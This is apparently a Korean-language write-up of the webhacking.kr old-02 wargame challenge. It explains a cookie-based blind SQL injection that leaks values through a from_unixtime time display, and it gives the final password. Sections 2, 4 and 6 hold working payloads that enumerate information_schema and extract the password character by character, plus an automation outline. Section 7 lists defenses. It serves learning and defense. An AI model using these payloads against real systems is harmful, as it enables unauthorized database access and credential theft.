# webhacking.kr old-02 Writeup

**유형:** Cookie 기반 Blind SQL Injection
**목표:** `admin.php`의 비밀번호를 알아내 클리어
**최종 답:** `kudos_to_beistlab`

---

## 1. 문제 상황

- 첫 페이지에는 내용이 없고, 소스 주석에 `admin.php`로 가 보라는 힌트가 있음
- `admin.php`는 비밀번호 입력 페이지이고 추가 힌트는 없음
- 첫 페이지에 다른 문제엔 없는 **`time` 쿠키**가 존재
- 소스 주석에 `time` 쿠키 값에 따라 바뀌는 **시간 값**이 표시됨

## 2. 취약점 파악 (블랙박스 역추론)

서버 소스는 볼 수 없으므로, 입력(쿠키)을 바꿔 출력(시간)의 변화를 관찰해 내부 동작을 추론한다.

- 쿠키 `time`에 `select 1` → 주석 시간이 1에 해당하는 값
- 쿠키 `time`에 `select 2` → 주석 시간이 2에 해당하는 값

→ **쿠키 값이 검증 없이 쿼리에 삽입되어 실행되고, 그 결과 숫자가 시간으로 변환되어 반환된다**는 결론.

### 추론한 서버 코드 (실제 소스 아님, 동작을 설명하는 최소 모델)

```php
$time = $_COOKIE['time'];
$sql  = "select from_unixtime($time)";
$row  = mysqli_fetch_array(mysqli_query($db, $sql));
echo "<!-- $row[0] -->";
```

- `$time`을 쿼리 문자열에 그대로 이어붙임 → 파라미터 바인딩 없음 → SQL Injection
- `from_unixtime(N)` : 숫자 N을 "1970-01-01 기준 N초 뒤 시각"으로 변환
- 결과 시간을 HTML 주석에 출력

공격 쿠키 삽입 시 쿼리 전개:

```sql
select from_unixtime( (select ascii(substring(pw,1,1)) from admin_area_pw) )
```

안쪽 서브쿼리 결과(예: 107)가 `from_unixtime`에 들어가 `00:01:47`로 출력된다.

## 3. 핵심 원리

### 3-1. 왜 ascii + substring인가
- 시간 변환 통로(`from_unixtime`)에는 **숫자만** 통과 가능. 문자열을 그대로 넣으면 변환 실패/에러.
- `substring(X, i, 1)` : 문자열 X의 i번째 글자 1개를 자름
- `ascii(...)` : 그 글자를 아스키 숫자(0~255)로 변환
- → 문자를 숫자로 바꿔 한 글자씩 빼낸 뒤, 받은 쪽에서 `chr()`로 문자 복원

### 3-2. 값 추출형 Blind
- 일반 Boolean blind: 참/거짓만 새어나와 글자당 이진탐색(약 7회)
- 이 문제: **결과 숫자가 그대로** 시간에 실려 나옴 → 질문 1회 = 글자 1개

### 3-3. 시간 → 숫자 역변환
- 서버: 숫자 → `from_unixtime` → 시간
- 공격자: 시간 → 숫자 (정석: `분 x 60 + 초`)
- Writeup의 `calculate_time()`은 응답 고정 위치 글자를 읽어 자릿수별 가중치로 합산
  - 분 자리 x 60 + 초 십의 자리 x 10 + 초 일의 자리 x 1
  - 예: `00:01:47` → `1x60 + 4x10 + 7x1 = 107`

## 4. 단계별 페이로드

각 서브쿼리를 `time` 쿠키에 넣고, 반환된 시간을 숫자로 역산해 다음 단계로 진행.

### 정보가 없는 상태에서 information_schema로 구조 정찰
DB는 자기 구조(DB/테이블/컬럼 목록)를 `information_schema`에 기록한다. 이를 역이용해 깜깜이 상태에서 구조를 캐낸다.

**① 현재 DB의 테이블 개수**
```sql
(select count(*) from information_schema.tables where table_schema=database())
```
결과 2 (`database()`는 현재 사용 중인 DB 이름을 반환)

**② 테이블 이름 길이** (`limit 시작,개수`로 한 줄씩)
```sql
(select length(table_name) from information_schema.tables where table_schema=database() limit 0,1)
(select length(table_name) from information_schema.tables where table_schema=database() limit 1,1)
```
결과 3, 13

**③ 테이블 이름 한 글자씩** (substring 시작 위치를 1,2,3...로 증가)
```sql
(select ascii(substring(table_name,1,1)) from information_schema.tables where table_schema=database() limit 1,1)
```
반복 복원 → `log`, `admin_area_pw`

**④ 대상 테이블의 컬럼 개수**
```sql
(select count(*) from information_schema.columns where table_name='admin_area_pw')
```
결과 1 (테이블 이름은 ③에서 확보했으므로 문자열로 직접 지정)

**⑤ 컬럼 이름 길이 + 글자**
```sql
(select length(column_name) from information_schema.columns where table_name='admin_area_pw' limit 0,1)
(select ascii(substring(column_name,1,1)) from information_schema.columns where table_name='admin_area_pw' limit 0,1)
```
결과 `pw`

**⑥ 비밀번호 길이 + 글자** (실제 데이터 테이블 직접 조회)
```sql
(select length(pw) from admin_area_pw)
(select ascii(substring(pw,1,1)) from admin_area_pw)
```
substring 위치를 1부터 길이까지 반복 → `kudos_to_beistlab`

> 참고: `admin_area_pw`는 행이 1개뿐이라 `limit` 없이도 서브쿼리가 단일 값을 반환한다. 행이 여럿일 수 있는 일반 상황에서는 `limit 0,1`을 붙여 한 줄만 집는 것이 정석.

## 5. 반복 패턴 요약

| 질문 | 페이로드 |
|------|----------|
| 몇 개 있나 | `count(*)` |
| 이름/값 길이 | `length(...)` |
| i번째 글자 | `ascii(substring(X, i, 1))` |
| 여러 줄 중 한 줄 | `limit 시작,1` |

정찰 경로: `information_schema.tables` → `information_schema.columns` → 실제 테이블

## 6. 자동화 흐름 (Python)

1. `calculate_time()` : 응답 HTML의 시간 표시를 파싱해 숫자로 역산
2. 요청 함수 : `time` 쿠키에 페이로드 삽입, PHPSESSID 동봉하여 requests 전송
3. `select length(pw)`로 비밀번호 길이 확보
4. i를 1..길이로 돌며 `ascii(substring(pw,i,1))` → 숫자 → `chr()` → 이어붙이기
5. 완성 문자열을 `admin.php`에 입력

## 7. 방어

- **Prepared Statement (파라미터 바인딩)** 사용 → 쿠키 값이 쿼리 구조가 아닌 순수 데이터로만 처리되어 injection 자체가 성립하지 않음
- 모든 사용자 입력(쿠키, 헤더 포함) 검증. GET/POST뿐 아니라 쿠키·User-Agent·Referer도 조작 가능한 입력임
- DB 계정 최소 권한 부여, `information_schema` 접근 제한
```
